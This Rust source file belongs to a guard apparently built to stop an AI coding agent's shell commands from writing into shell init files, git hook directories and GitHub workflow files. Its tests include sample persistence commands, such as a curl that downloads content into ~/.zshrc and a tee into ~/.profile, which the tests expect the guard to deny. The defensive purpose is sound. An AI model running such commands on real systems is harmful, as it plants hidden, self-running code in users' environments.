//! Writes onto protected files by programs other than `>` / `rm` (backlog 8cb24a67;
//! docs/specs/blastguard-policy.md section 0). Called from [`crate::mission::apply`] on a command
//! the filter resolved to Allow.
//!
//! One generic mechanism, driven by the data table `rules/protected_write.toml`: for each simple
//! command (seen through `timeout` / `env` / `nohup` / `sudo` / `xargs` ... wrappers, `&&` `;`
//! `|`, subshells and `sh -c`), the table says which operands the program writes; each such
//! operand that is determined is resolved and Deny when it is a protected path. A protected
//! path is a shell init file in the home directory, anything under `.git/hooks`, and anything
//! under `.githooks` of a MAIN checkout. Reading one (`cp ~/.bashrc /tmp/x`, `cat`) is Allow,
//! and so is every other write.
//!
//! Undeterminable is Allow here (the policy's lean): an operand whose value the line does not
//! determine is not judged (the target-variable rule in `project_policy` owns that case). The
//! hook's own table failing to parse is the one restrictive case (`rules failed to load`).

use crate::detect::expand::{policy_commands, WordVal};
use crate::facts::fileops::{class, FileopsFacts};
use crate::model::Decision;
use crate::project_policy::{
    basename, hook_env, in_place_targets, known, shell_c_script, views, MAX_SHELL_C_DEPTH,
};
use crate::ruleengine::{Family, Outcome, RuleSet};
use serde::Deserialize;
use std::path::{Component, Path, PathBuf};
use std::sync::OnceLock;

const BUNDLED: &str = include_str!("../rules/protected_write.toml");

#[derive(Debug, Deserialize)]
struct Protected {
    home_files: Vec<String>,
    git_hook_dirs: Vec<String>,
    main_only_dirs: Vec<String>,
}

#[derive(Debug, Deserialize)]
struct Writer {
    name: String,
    kind: String,
    #[serde(default)]
    moves: bool,
    #[serde(default)]
    value_flags: Vec<String>,
    #[serde(default)]
    exempt_flags: Vec<String>,
    #[serde(default)]
    min_operands: usize,
    #[serde(default)]
    requires_flag: Vec<String>,
    #[serde(default)]
    keys: Vec<String>,
}

#[derive(Debug, Deserialize)]
struct Table {
    protected: Protected,
    writer: Vec<Writer>,
}

fn table() -> Option<&'static Table> {
    static T: OnceLock<Option<Table>> = OnceLock::new();
    T.get_or_init(|| toml::from_str(BUNDLED).ok()).as_ref()
}

/// The home init files and the directories (as `/`-joined component sequences) this table
/// protects, for [`crate::detect`]'s over-limit brace reading. `None`: the table failed to load.
pub(crate) fn protected_name_entries() -> Option<Vec<String>> {
    let p = &table()?.protected;
    Some(
        p.home_files
            .iter()
            .chain(&p.git_hook_dirs)
            .chain(&p.main_only_dirs)
            .cloned()
            .collect(),
    )
}

/// The reason of an added Deny, `None` when no write operand of the command is protected.
pub fn deny(cmd: &str, cwd: &str) -> Option<String> {
    let Some(t) = table() else {
        return Some(
            "blastguard rules failed to load: rules/protected_write.toml is unreadable".to_string(),
        );
    };
    if let Some(reason) = check_line(cmd, Some(cwd.to_string()), t, 0, &protected_view) {
        return Some(reason);
    }
    // A `cd` inside `( ... )` ends with the group, but `check_line` reads the line flat and keeps
    // it. So on a line with a group, every command is also judged as if no `cd` took effect.
    if !cmd.contains('(') {
        return None;
    }
    crate::project_policy::simple_command_texts(cmd, cwd)
        .iter()
        .find_map(|piece| check_line(piece, Some(cwd.to_string()), t, 0, &protected_view))
}

/// What one command view is refused for (`None`: nothing).
type ViewJudge = dyn Fn(&[WordVal], Option<&str>, &Table) -> Option<String>;

fn protected_view(view: &[WordVal], cwd: Option<&str>, t: &Table) -> Option<String> {
    check_view(view, cwd, t).map(|hit| reason(&hit))
}

/// The reason a `cp` / `mv` / `install` / `ln` / `rm` / `unlink` / `rmdir` in `cmd` changes a
/// GitHub Actions workflow file (backlog 83cd0f9a), or `None`. Judged: what the command writes
/// (destination, landing path in a directory) and what it removes or moves away. A `cp` / `ln`
/// source is only read and is not judged. The reason is the one of the rule
/// `fileops-workflow-file` (`rules/fileops.toml`), which the mission filter keeps. An operand
/// whose value the line does not determine is not judged.
pub fn workflow_deny(cmd: &str, cwd: &str) -> Option<String> {
    // An unreadable table is already refused by `deny`, which runs first.
    let t = table()?;
    let start = (!cwd.is_empty()).then(|| cwd.to_string());
    check_line(cmd, start, t, 0, &workflow_view)
}

fn workflow_view(view: &[WordVal], cwd: Option<&str>, t: &Table) -> Option<String> {
    let (head, args) = view.split_first()?;
    let name = basename(known(head)?);
    let cwd = cwd.unwrap_or("");
    let targets: Vec<String> = match name {
        "cp" | "mv" | "install" | "ln" => {
            let w = t.writer.iter().find(|w| w.name == name)?;
            dest_targets(w, args, cwd)
        }
        "rm" | "unlink" | "rmdir" => split(args, &[], false)
            .operands
            .into_iter()
            .flatten()
            .collect(),
        _ => return None,
    };
    targets
        .iter()
        .any(|p| lands_in_workflows(p, cwd))
        .then(|| workflow_reason(name))
}

/// As spelled (under `cwd` when relative), or where the symlinks on the way lead.
fn lands_in_workflows(path: &str, cwd: &str) -> bool {
    let spelled = if cwd.is_empty() || path.starts_with('/') {
        path.to_string()
    } else {
        format!("{}/{path}", cwd.trim_end_matches('/'))
    };
    crate::exclude::is_workflow_path(&spelled)
        || (!cwd.is_empty()
            && crate::exclude::is_workflow_path(&resolve(path, cwd).to_string_lossy()))
}

fn workflow_reason(tool: &str) -> String {
    let facts = FileopsFacts {
        tool: tool.to_string(),
        classes: vec![class::WORKFLOW_FILE.to_string()],
        ..FileopsFacts::default()
    };
    match RuleSet::bundled_for(Family::Fileops)
        .evaluate_fileops(&facts)
        .0
    {
        Outcome::Covered(Decision::Ask(r) | Decision::Deny(r)) => r,
        // An unreadable or uncovering rule table still refuses (restrictive side).
        _ => {
            "changing a GitHub Actions workflow file needs the user's explicit request".to_string()
        }
    }
}

/// `cwd` is the directory the line starts in; `None` when the line moved to a directory it does
/// not determine (`cd "$X"`, `cd -`, `popd`). The working directory is tracked left to right
/// through `cd` / `pushd` and `env -C`; a `sh -c` script starts in the directory it is run from.
/// A `( ... )` group is not scoped separately here (its `cd` stays in effect); `deny` covers that.
fn check_line(
    cmd: &str,
    cwd: Option<String>,
    t: &Table,
    depth: usize,
    judge: &ViewJudge,
) -> Option<String> {
    let env = hook_env(cwd.as_deref().unwrap_or(""));
    // An unreadable line is judged by the other layers; nothing here is determined.
    let cmds = policy_commands(cmd, &env).ok()?;
    let mut dir = cwd;
    for c in &cmds {
        let vs = views(&c.argv);
        let mut view_dir = dir.clone();
        for (i, v) in vs.iter().enumerate() {
            if i > 0 {
                view_dir = after_wrapper(vs[i - 1], v, view_dir);
            }
            if let Some(r) = judge(v, view_dir.as_deref(), t) {
                return Some(r);
            }
            if depth < MAX_SHELL_C_DEPTH {
                if let Some(script) = shell_c_script(v) {
                    if let Some(r) = check_line(&script, view_dir.clone(), t, depth + 1, judge) {
                        return Some(r);
                    }
                }
            }
        }
        dir = after_cd(&c.argv, dir);
    }
    None
}

/// One simple command of a line, with the directory it runs in (`None`: not determined).
/// `words` are the determined words of the command (an undetermined word is `$?`).
pub(crate) struct DirCmd {
    pub words: Vec<String>,
    /// The source text of each word (parallel to `words`), quotes included.
    pub raws: Vec<String>,
    pub dir: Option<String>,
}

/// Every simple command of `cmd` (wrapper views and literal `sh -c` scripts included) with the
/// directory it runs in, tracked left to right as `check_line` does (flat: a `( ... )` group
/// is not scoped, and a `cd` is assumed to run). `None`: the line cannot be read.
pub(crate) fn commands_with_dirs(cmd: &str, cwd: Option<&str>) -> Option<Vec<DirCmd>> {
    let mut out = Vec::new();
    collect_dirs(cmd, cwd.map(str::to_string), 0, &mut out)?;
    Some(out)
}

fn collect_dirs(cmd: &str, cwd: Option<String>, depth: usize, out: &mut Vec<DirCmd>) -> Option<()> {
    let env = hook_env(cwd.as_deref().unwrap_or(""));
    let cmds = policy_commands(cmd, &env).ok()?;
    let mut dir = cwd;
    for c in &cmds {
        let vs = views(&c.argv);
        let mut view_dir = dir.clone();
        for (i, v) in vs.iter().enumerate() {
            if i > 0 {
                view_dir = after_wrapper(vs[i - 1], v, view_dir);
            }
            let off = c.argv.len().saturating_sub(v.len());
            out.push(DirCmd {
                raws: c.argv_raw.get(off..).unwrap_or(&[]).to_vec(),
                words: v
                    .iter()
                    .map(|w| known(w).unwrap_or("$?").to_string())
                    .collect(),
                dir: view_dir.clone(),
            });
            if depth < MAX_SHELL_C_DEPTH {
                if let Some(script) = shell_c_script(v) {
                    collect_dirs(&script, view_dir.clone(), depth + 1, out)?;
                }
            }
        }
        dir = after_cd(&c.argv, dir);
    }
    Some(())
}

/// The directory a command runs in after the wrapper words `outer[..outer.len() - inner.len()]`
/// (only when `inner` is the tail of `outer`): `env -C DIR` / `--chdir DIR` moves it.
pub(crate) fn after_wrapper(
    outer: &[WordVal],
    inner: &[WordVal],
    dir: Option<String>,
) -> Option<String> {
    let same_tail = outer.len() > inner.len()
        && std::ptr::eq(outer.as_ptr_range().end, inner.as_ptr_range().end);
    if !same_tail {
        return dir;
    }
    let removed = &outer[..outer.len() - inner.len()];
    if removed.first().and_then(known).map(basename) != Some("env") {
        return dir;
    }
    let mut dir = dir;
    let mut i = 1;
    while i < removed.len() {
        let Some(tok) = known(&removed[i]) else {
            // an option word that is not determined may be `-C`
            return None;
        };
        if tok == "-C" || tok == "--chdir" {
            dir = match removed.get(i + 1).and_then(known) {
                Some(d) => join_dir(d, dir.as_deref()),
                None => None,
            };
            i += 2;
            continue;
        }
        if let Some(d) = tok.strip_prefix("--chdir=") {
            dir = join_dir(d, dir.as_deref());
        } else if let Some(d) = tok.strip_prefix("-C").filter(|d| !d.is_empty()) {
            dir = join_dir(d, dir.as_deref());
        }
        i += 1;
    }
    dir
}

/// The directory after `cd DIR` / `pushd DIR` (`popd` and an undetermined target: `None`).
/// Any other command leaves it unchanged.
pub(crate) fn after_cd(argv: &[WordVal], dir: Option<String>) -> Option<String> {
    let Some(name) = argv.first().and_then(known).map(basename) else {
        return dir;
    };
    match name {
        "popd" => return None,
        "cd" | "pushd" => {}
        _ => return dir,
    }
    let mut operand: Option<&WordVal> = None;
    let mut opts_done = false;
    for w in &argv[1..] {
        match known(w) {
            Some("--") if !opts_done => opts_done = true,
            Some(t) if !opts_done && t.starts_with('-') && t.len() > 1 => {
                if t == "-" {
                    return None;
                }
            }
            _ => {
                operand = Some(w);
                break;
            }
        }
    }
    let Some(w) = operand else {
        // bare `cd`: the home directory
        return std::env::var("HOME").ok().filter(|h| !h.is_empty());
    };
    let d = known(w)?;
    if d == "-" {
        return None;
    }
    if !d.starts_with('/') && !d.starts_with('.') && !d.starts_with('~') {
        // a bare name may be looked up through CDPATH
        if std::env::var("CDPATH").is_ok_and(|c| !c.is_empty()) {
            return None;
        }
    }
    join_dir(d, dir.as_deref())
}

/// `d` taken from `base` (`None` base: only an absolute / home-relative `d` is determined).
fn join_dir(d: &str, base: Option<&str>) -> Option<String> {
    let d = if d == "~" || d.starts_with("~/") {
        let home = std::env::var("HOME").ok().filter(|h| !h.is_empty())?;
        format!("{home}{}", &d[1..])
    } else {
        d.to_string()
    };
    if d.starts_with('/') {
        return Some(resolve(&d, "/").display().to_string());
    }
    Some(resolve(&d, base?).display().to_string())
}

fn reason(path: &str) -> String {
    format!(
        "blastguard: this command writes onto the protected path {path} (a shell init file, `.git/hooks/*`, \
         or `.githooks/*` of the main checkout). These run by themselves, so an unreviewed write persists \
         code execution (backlog 8cb24a67, docs/specs/blastguard-policy.md section 0). Reading it is Allow; \
         if the user wants this edit, show them the `!` line below."
    )
}

/// The first protected path a program of `view` writes, as the user spelled it.
fn check_view(view: &[WordVal], cwd: Option<&str>, t: &Table) -> Option<String> {
    let name = basename(view.first().and_then(known)?);
    let w = t.writer.iter().find(|w| w.name == name)?;
    let args = &view[1..];
    let targets = match w.kind.as_str() {
        "dest" => dest_targets(w, args, cwd.unwrap_or("")),
        "all" => all_targets(w, args),
        "last" => last_target(w, args),
        "keyed" => keyed_values(args, &w.keys),
        "tar" => tar_targets(args),
        "inplace" => in_place_targets(name, args)
            .into_iter()
            .filter_map(|x| known(x).map(str::to_string))
            .collect(),
        // an unknown kind in the table is a bug the unit test catches; not judged here
        _ => Vec::new(),
    };
    targets.into_iter().find(|p| match cwd {
        Some(c) => is_protected(p, c, &t.protected),
        None => is_protected_undetermined(p, &t.protected),
    })
}

/// Operands and flags of `args`. `None` stands for an operand whose value is not determined.
struct Split {
    operands: Vec<Option<String>>,
    flags: Vec<String>,
    target_dir: Option<String>,
}

fn split(args: &[WordVal], value_flags: &[String], dest_mode: bool) -> Split {
    let mut s = Split {
        operands: Vec::new(),
        flags: Vec::new(),
        target_dir: None,
    };
    let mut i = 0;
    let mut opts_done = false;
    while i < args.len() {
        let w = &args[i];
        i += 1;
        let Some(t) = known(w) else {
            s.operands.push(None);
            continue;
        };
        if opts_done || !t.starts_with('-') || t == "-" {
            s.operands.push(Some(t.to_string()));
            continue;
        }
        if t == "--" {
            opts_done = true;
            continue;
        }
        s.flags.push(t.to_string());
        let takes_value = value_flags.iter().any(|f| f == t)
            || (dest_mode && (t == "-t" || t == "--target-directory"));
        if takes_value {
            let v = args.get(i).and_then(known).map(str::to_string);
            i += 1;
            if dest_mode && (t == "-t" || t == "--target-directory") {
                s.target_dir = v;
            }
        } else if dest_mode {
            if let Some(v) = t.strip_prefix("--target-directory=") {
                s.target_dir = Some(v.to_string());
            } else if let Some(v) = t.strip_prefix("-t") {
                if !t.starts_with("--") && !v.is_empty() {
                    s.target_dir = Some(v.to_string());
                }
            }
        }
    }
    s
}

/// `flag` is given: exactly, as `--flag=value`, or (a single short letter) inside a short cluster.
fn has_flag(flags: &[String], flag: &str) -> bool {
    flags.iter().any(|f| {
        f == flag
            || (flag.starts_with("--") && f.starts_with(&format!("{flag}=")))
            || (flag.len() == 2
                && !flag.starts_with("--")
                && !f.starts_with("--")
                && flag.chars().nth(1).is_some_and(|c| f[1..].contains(c)))
    })
}

fn dest_targets(w: &Writer, args: &[WordVal], cwd: &str) -> Vec<String> {
    let s = split(args, &w.value_flags, true);
    let sources: Vec<&str> = s.operands.iter().flatten().map(String::as_str).collect();
    let mut out = Vec::new();
    // a landing directory receives each source under its own name
    let mut land = |dir: &str, srcs: &[&str]| {
        out.push(dir.to_string());
        for src in srcs {
            out.push(format!("{}/{}", dir.trim_end_matches('/'), basename(src)));
        }
    };
    if let Some(d) = &s.target_dir {
        land(d, &sources);
    } else if s.operands.len() >= 2 {
        if let Some(Some(last)) = s.operands.last() {
            let srcs: Vec<&str> = s
                .operands
                .iter()
                .take(s.operands.len() - 1)
                .flatten()
                .map(String::as_str)
                .collect();
            if !cwd.is_empty() && resolve(last, cwd).is_dir() {
                land(last, &srcs);
            } else {
                out.push(last.clone());
            }
        }
    }
    if w.moves {
        out.extend(sources.iter().map(|x| (*x).to_string()));
    }
    out
}

fn all_targets(w: &Writer, args: &[WordVal]) -> Vec<String> {
    let s = split(args, &w.value_flags, false);
    if w.exempt_flags.iter().any(|f| has_flag(&s.flags, f)) {
        return Vec::new();
    }
    s.operands.into_iter().flatten().collect()
}

fn last_target(w: &Writer, args: &[WordVal]) -> Vec<String> {
    let s = split(args, &w.value_flags, false);
    if !w.requires_flag.is_empty() && !w.requires_flag.iter().any(|f| has_flag(&s.flags, f)) {
        return Vec::new();
    }
    if s.operands.len() < w.min_operands.max(1) {
        return Vec::new();
    }
    s.operands.last().cloned().flatten().into_iter().collect()
}

/// The values of the `keys` options in `args` (known words only).
fn keyed_values(args: &[WordVal], keys: &[String]) -> Vec<String> {
    let toks: Vec<Option<&str>> = args.iter().map(known).collect();
    keyed_in(&toks, keys)
}

fn keyed_in(toks: &[Option<&str>], keys: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for (i, t) in toks.iter().enumerate() {
        let Some(t) = t else { continue };
        let next = || toks.get(i + 1).copied().flatten().map(str::to_string);
        for key in keys {
            if key.ends_with('=') {
                if let Some(v) = t.strip_prefix(key.as_str()) {
                    out.push(v.to_string());
                }
            } else if t == key {
                out.extend(next());
            } else if key.starts_with("--") {
                if let Some(v) = t.strip_prefix(&format!("{key}=")) {
                    out.push(v.to_string());
                }
            } else if t.starts_with('-') && !t.starts_with("--") && key.len() == 2 {
                // a short cluster: the key letter takes the rest of the cluster, else the next word
                let letter = key.chars().nth(1).unwrap_or('\0');
                if let Some(pos) = t[1..].find(letter) {
                    let rest = &t[1 + pos + letter.len_utf8()..];
                    if rest.is_empty() {
                        out.extend(next());
                    } else {
                        out.push(rest.to_string());
                    }
                }
            }
        }
    }
    out
}

fn tar_targets(args: &[WordVal]) -> Vec<String> {
    let mut toks: Vec<Option<String>> = args.iter().map(|w| known(w).map(str::to_string)).collect();
    // old style: the first word without a dash is the option cluster (`tar cf a.tar x`)
    if let Some(Some(first)) = toks.first_mut() {
        if !first.starts_with('-') {
            *first = format!("-{first}");
        }
    }
    let view: Vec<Option<&str>> = toks.iter().map(|t| t.as_deref()).collect();
    let letters: String = view
        .iter()
        .flatten()
        .filter(|t| t.starts_with('-') && !t.starts_with("--"))
        .map(|t| &t[1..])
        .collect();
    let long = |n: &str| view.iter().flatten().any(|t| *t == n);
    let write = letters.contains(['c', 'r', 'u'])
        || long("--create")
        || long("--append")
        || long("--update");
    let extract = letters.contains('x') || long("--extract") || long("--get");
    let mut out = Vec::new();
    if write {
        out.extend(keyed_in(&view, &["-f".to_string(), "--file".to_string()]));
    }
    if extract {
        out.extend(keyed_in(
            &view,
            &["-C".to_string(), "--directory".to_string()],
        ));
    }
    out
}

// ---------------------------------------------------------------- protected paths

/// Lexically collapse `.` / `..`, then resolve symlinks of the deepest existing ancestor.
pub(crate) fn resolve(raw: &str, cwd: &str) -> PathBuf {
    let p = Path::new(raw);
    let joined = if p.is_absolute() {
        p.to_path_buf()
    } else {
        Path::new(cwd).join(p)
    };
    let mut norm = PathBuf::new();
    for c in joined.components() {
        match c {
            Component::ParentDir => {
                norm.pop();
            }
            Component::CurDir => {}
            c => norm.push(c.as_os_str()),
        }
    }
    let mut tail: Vec<std::ffi::OsString> = Vec::new();
    let mut cur = norm.clone();
    loop {
        if let Ok(real) = std::fs::canonicalize(&cur) {
            let mut out = real;
            for part in tail.iter().rev() {
                out.push(part);
            }
            return out;
        }
        match (cur.file_name().map(|f| f.to_os_string()), cur.parent()) {
            (Some(name), Some(parent)) => {
                tail.push(name);
                cur = parent.to_path_buf();
            }
            _ => return norm,
        }
    }
}

fn lower_components(p: &Path) -> Vec<String> {
    p.components()
        .filter_map(|c| match c {
            Component::Normal(s) => Some(s.to_string_lossy().to_ascii_lowercase()),
            _ => None,
        })
        .collect()
}

fn is_protected(raw: &str, cwd: &str, pt: &Protected) -> bool {
    let path = resolve(raw, cwd);
    let comps = lower_components(&path);
    let spelled = lower_components(Path::new(raw));
    // hook directories, anywhere (the resolved and the spelled form)
    for dir in &pt.git_hook_dirs {
        let seq: Vec<String> = dir.split('/').map(str::to_ascii_lowercase).collect();
        for cs in [&comps, &spelled] {
            if let Some(at) = find_seq(cs, &seq) {
                if !hook_repo_is_scratchpad(&path, at) {
                    return true;
                }
            }
        }
    }
    for dir in &pt.main_only_dirs {
        let seq: Vec<String> = dir.split('/').map(str::to_ascii_lowercase).collect();
        if let Some(at) = find_seq(&comps, &seq) {
            if in_main_checkout(&path, at) && !hook_repo_is_scratchpad(&path, at) {
                return true;
            }
        }
    }
    is_home_file(&comps, pt)
}

/// The working directory is not determined (policy section 0 step 2: undeterminable and it may
/// reach a protected path is Deny). An absolute path does not depend on it. A relative one is
/// protected when its spelled tail matches a protected pattern: a hook directory anywhere, or a
/// shell init file name (`.zshrc`, `.config/fish/config.fish`) at its end.
fn is_protected_undetermined(raw: &str, pt: &Protected) -> bool {
    if raw.starts_with('/') || raw == "~" || raw.starts_with("~/") {
        return is_protected(raw, "/", pt);
    }
    let spelled = lower_components(Path::new(raw));
    let seqs = |dirs: &[String]| -> bool {
        dirs.iter().any(|d| {
            let seq: Vec<String> = d.split('/').map(str::to_ascii_lowercase).collect();
            find_seq(&spelled, &seq).is_some()
        })
    };
    if seqs(&pt.git_hook_dirs) || seqs(&pt.main_only_dirs) {
        return true;
    }
    pt.home_files.iter().any(|f| {
        let seq: Vec<String> = f.split('/').map(str::to_ascii_lowercase).collect();
        spelled.len() >= seq.len() && spelled[spelled.len() - seq.len()..] == seq[..]
    })
}

fn find_seq(hay: &[String], seq: &[String]) -> Option<usize> {
    if seq.is_empty() || hay.len() < seq.len() {
        return None;
    }
    (0..=hay.len() - seq.len()).find(|&i| hay[i..i + seq.len()] == *seq)
}

/// The directory made of the first `n` normal components of `path` (root kept).
fn prefix_dir(path: &Path, n: usize) -> PathBuf {
    let mut out = PathBuf::new();
    let mut seen = 0;
    for c in path.components() {
        if matches!(c, Component::Normal(_)) {
            if seen == n {
                break;
            }
            seen += 1;
        }
        out.push(c.as_os_str());
    }
    out
}

/// Is the repository holding a `.git/hooks` path a throwaway one under a Claude session scratchpad?
fn hook_repo_is_scratchpad(path: &Path, at: usize) -> bool {
    crate::mission::in_session_scratchpad(&prefix_dir(path, at))
}

/// Is the nearest enclosing `.git` of the path's `at`-th component a directory (a main checkout)?
/// No enclosing repository, or a `.git` file (linked worktree) is not.
fn in_main_checkout(path: &Path, at: usize) -> bool {
    let mut cur = Some(prefix_dir(path, at));
    while let Some(d) = cur {
        if let Ok(m) = std::fs::symlink_metadata(d.join(".git")) {
            return m.is_dir();
        }
        cur = d.parent().map(Path::to_path_buf);
    }
    false
}

fn is_home_file(comps: &[String], pt: &Protected) -> bool {
    let files: Vec<Vec<String>> = pt
        .home_files
        .iter()
        .map(|f| f.split('/').map(str::to_ascii_lowercase).collect())
        .collect();
    let mut homes: Vec<Vec<String>> = Vec::new();
    if let Ok(h) = std::env::var("HOME") {
        if !h.is_empty() {
            homes.push(lower_components(&resolve(&h, "/")));
            homes.push(lower_components(Path::new(&h)));
        }
    }
    for home in &homes {
        if comps.len() > home.len() && comps[..home.len()] == home[..] {
            let rest = &comps[home.len()..];
            if files.iter().any(|f| f[..] == *rest) {
                return true;
            }
        }
    }
    // a home directory by convention, whatever $HOME says: /Users/<n>, /home/<n>, /root
    let rest: Option<&[String]> = match comps.first().map(String::as_str) {
        Some("users" | "home") if comps.len() > 2 => Some(&comps[2..]),
        Some("root") => Some(&comps[1..]),
        _ => None,
    };
    rest.is_some_and(|r| files.iter().any(|f| f[..] == *r))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn table_parses_and_every_kind_is_known() {
        let t = table().expect("rules/protected_write.toml must parse");
        for w in &t.writer {
            assert!(
                ["dest", "all", "last", "keyed", "tar", "inplace"].contains(&w.kind.as_str()),
                "unknown writer kind {:?} for {}",
                w.kind,
                w.name
            );
        }
    }

    #[test]
    fn reading_and_ordinary_writes_are_not_denied() {
        for c in [
            "cp ~/.bashrc /tmp/x",
            "cat ~/.bashrc",
            "cp a b",
            "curl -o /tmp/out https://e.x/a",
            "tar -xf a.tar",
        ] {
            assert_eq!(deny(c, "/tmp"), None, "{c}");
        }
    }

    #[test]
    fn home_file_writes_are_denied_through_wrappers() {
        let h = std::env::var("HOME").unwrap_or_default();
        if h.is_empty() {
            return;
        }
        for c in [
            format!("cp a {h}/.bashrc"),
            format!("timeout 5 curl -so {h}/.zshrc https://e.x/a"),
            format!("sh -c 'tee {h}/.profile'"),
        ] {
            assert!(deny(&c, "/tmp").is_some(), "{c}");
        }
    }
}
